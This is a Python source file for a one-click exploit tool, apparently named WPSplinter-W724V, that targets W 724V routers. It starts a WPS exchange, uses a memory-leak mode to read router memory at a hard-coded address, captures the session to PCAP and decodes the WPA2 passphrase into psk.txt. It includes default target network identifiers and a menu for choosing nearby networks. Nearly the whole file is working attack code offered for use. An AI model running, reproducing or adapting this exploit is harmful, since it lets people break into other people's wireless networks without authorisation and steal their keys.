#!/usr/bin/env python3
"""One-click W 724V memory read, live PCAP, and psk.txt beside this EXE."""

from __future__ import annotations

import argparse
import asyncio
import io
import json
import uuid
from contextlib import redirect_stderr, redirect_stdout
from datetime import datetime, timezone
from pathlib import Path

import wifit3
from rich.panel import Panel
from rich.text import Text

from adapter_discovery import available_cards
import capture_live_pcap
from capture_live_pcap import open_pair
from portable_core import application_dir, finalize_capture


DEFAULT_BSSID = "58:2a:f7:da:51:83"
DEFAULT_SSID = "WLAN-8YUCCZ"
DEFAULT_ADDRESS = 0x0044D158
WIFIT3_BUILD_COMMIT = "16649998f27e1415c221c4ceadcb54b2035c2c90"


async def execute(args: argparse.Namespace, console=None) -> int:
    base = application_dir()
    run_id = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%SZ-") + uuid.uuid4().hex[:6]
    run_dir = base / "runs" / run_id
    run_dir.mkdir(parents=True, exist_ok=False)
    pcap = run_dir / "wps-session.pcap"
    raw = run_dir / "wps-context.bin"
    psk = base / "psk.txt"
    report_path = run_dir / "result.json"
    report = {
        "target": {"ssid": args.ssid, "bssid": args.bssid, "channel": args.channel,
                   "read_address": f"0x{args.address:08x}", "read_length": args.length},
        "capture_card": args.capture_card,
        "transmit_card": args.transmit_card,
        "started_at_utc": datetime.now(timezone.utc).isoformat(),
        "pcap": pcap.name,
        "raw_context": raw.name,
    }
    capture_args = argparse.Namespace(
        bssid=args.bssid, ssid=args.ssid, channel=args.channel,
        capture_card=args.capture_card, transmit_card=args.transmit_card,
        mode="leak", address=args.address, length=args.length,
        wait=args.wait, pre_roll=args.pre_roll, post_roll=args.post_roll,
        out=pcap, raw_out=raw,
    )
    if console is not None:
        capture_args.pair_callback = lambda tx, rx: console.print(
            f"[cyan]Adapters:[/] {tx.name} WPS / {rx.name} capture")
    try:
        if console is None:
            status = await capture_live_pcap.run(capture_args)
        else:
            session_log = io.StringIO()
            try:
                with console.status("[magenta]Capturing the WPS exchange and memory response...[/]",
                                    spinner="dots12"):
                    with redirect_stdout(session_log), redirect_stderr(session_log):
                        status = await capture_live_pcap.run(capture_args)
            finally:
                (run_dir / "session.log").write_text(session_log.getvalue(), encoding="utf-8")
        if status != 0:
            report["status"] = "capture_failed"
            reply = getattr(capture_args, "probe_reply", "no probe result")
            message = f"No verified memory response ({reply}); psk.txt was not updated."
            if reply == "no WSC_START":
                message += " Restart the router before retrying."
            console.print(f"[bold red]{message}[/]") if console else print(message)
            return 1
        if console is None:
            result = finalize_capture(raw, pcap, psk, args.bssid)
        else:
            with console.status("[cyan]Checking the live PCAP and decoding the PSK...[/]",
                                spinner="dots12"):
                result = finalize_capture(raw, pcap, psk, args.bssid)
        report.update({key: value for key, value in result.items() if key != "psk"})
        report["psk_characters"] = len(result["psk"])
        report["status"] = "success"
        if console is None:
            print(f"Recovered PSK: {result['psk']}")
            print(f"PSK saved to {psk}")
            print(f"Live evidence saved to {run_dir}")
        else:
            key_line = Text.assemble(("PSK  ", "bold green"),
                                     (result["psk"], "bold white"))
            console.print(Panel(key_line, title="[bold green]RECOVERED[/]",
                                border_style="bright_green"))
            console.print(f"[green]Saved:[/] {psk}")
            console.print(f"[green]Evidence:[/] {run_dir}")
        return 0
    except Exception as exc:
        report["status"] = "error"
        report["error"] = str(exc)
        if console is None:
            print(f"Experiment failed: {exc}")
            print("psk.txt was not updated.")
        else:
            console.print(f"[bold red]Experiment failed:[/] {exc}")
            console.print("[yellow]psk.txt was not updated.[/]")
            console.print(f"[yellow]Run details:[/] {run_dir}")
        return 1
    finally:
        if hasattr(capture_args, "selected_transmit_card"):
            report["selected_transmit_card"] = capture_args.selected_transmit_card
            report["selected_capture_card"] = capture_args.selected_capture_card
        if hasattr(capture_args, "probe_reply"):
            report["probe_reply"] = capture_args.probe_reply
            report["probe_associated"] = capture_args.probe_associated
        report["finished_at_utc"] = datetime.now(timezone.utc).isoformat()
        report_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")


async def _check_pair(cards, channel: int) -> None:
    transmitter, monitor = await open_pair(cards, "auto", "auto", channel=channel)
    try:
        print(f"Accessible pair on channel {channel}: "
              f"{transmitter.name} TX, {monitor.name} capture")
    finally:
        await transmitter.close()
        await monitor.close()


def self_test(channel: int) -> int:
    cards = available_cards()
    print(f"wifit3 {wifit3.__version__} (build: {WIFIT3_BUILD_COMMIT[:8]})")
    print("Supported USB Wi-Fi adapters:")
    for card in cards:
        support = card.driver.FAKE_MAC.value
        print(f"  {card.name}: {card.description} [active monitor: {support}]")
    try:
        asyncio.run(_check_pair(cards, channel))
    except Exception as exc:
        print(f"No accessible WPS/PCAP pair: {exc}")
        return 1
    return 0


def recover_existing_run(run_dir: Path, bssid: str) -> int:
    """Finish a captured run after a parser update, without transmitting again."""
    run_dir = run_dir.resolve()
    report_path = run_dir / "recovery.json"
    report = {"source_run": str(run_dir),
              "processed_at_utc": datetime.now(timezone.utc).isoformat()}
    try:
        result = finalize_capture(
            run_dir / "wps-context.bin", run_dir / "wps-session.pcap",
            application_dir() / "psk.txt", bssid)
        report.update({key: value for key, value in result.items() if key != "psk"})
        report["psk_characters"] = len(result["psk"])
        report["status"] = "success"
        print(f"PSK saved to {application_dir() / 'psk.txt'}")
        return 0
    except Exception as exc:
        report["status"] = "error"
        report["error"] = str(exc)
        print(f"Saved-run recovery failed: {exc}")
        return 1
    finally:
        report_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--version", action="version",
                        version=f"WPSplinter-W724V / wifit3 {wifit3.__version__} "
                                f"(upstream {WIFIT3_BUILD_COMMIT[:8]})")
    parser.add_argument("--ssid", default=DEFAULT_SSID)
    parser.add_argument("--bssid", default=DEFAULT_BSSID)
    parser.add_argument("--channel", type=int, default=1)
    parser.add_argument("--address", type=lambda text: int(text, 0), default=DEFAULT_ADDRESS)
    parser.add_argument("--length", type=int, default=768,
                        help="read enough memory for a 63-byte WPA2 passphrase")
    parser.add_argument("--capture-card", default="auto")
    parser.add_argument("--transmit-card", default="auto")
    parser.add_argument("--wait", type=float, default=8.0)
    parser.add_argument("--pre-roll", type=float, default=2.0)
    parser.add_argument("--post-roll", type=float, default=2.0)
    parser.add_argument("--self-test", action="store_true", help="list adapters without radio traffic")
    parser.add_argument("--recover-run", type=Path,
                        help="verify an existing run and write psk.txt without radio traffic")
    parser.add_argument("--no-menu", action="store_true", help="run without WLAN selection")
    parser.add_argument("--menu-preview", action="store_true",
                        help="scan, select and confirm a WLAN without transmitting")
    parser.add_argument("--no-pause", action="store_true", help="exit without waiting for Enter")
    args = parser.parse_args()
    if not 537 <= args.length <= 1398:
        parser.error("--length must be between 537 and 1398 to fit a full passphrase")
    try:
        if args.self_test:
            return self_test(args.channel)
        if args.recover_run:
            return recover_existing_run(args.recover_run, args.bssid)
        if args.no_menu:
            return asyncio.run(execute(args))
        from interactive_menu import run_menu

        return asyncio.run(run_menu(args))
    finally:
        if not args.self_test and not args.no_pause:
            try:
                input("Press Enter to close this window...")
            except EOFError:
                pass


if __name__ == "__main__":
    raise SystemExit(main())
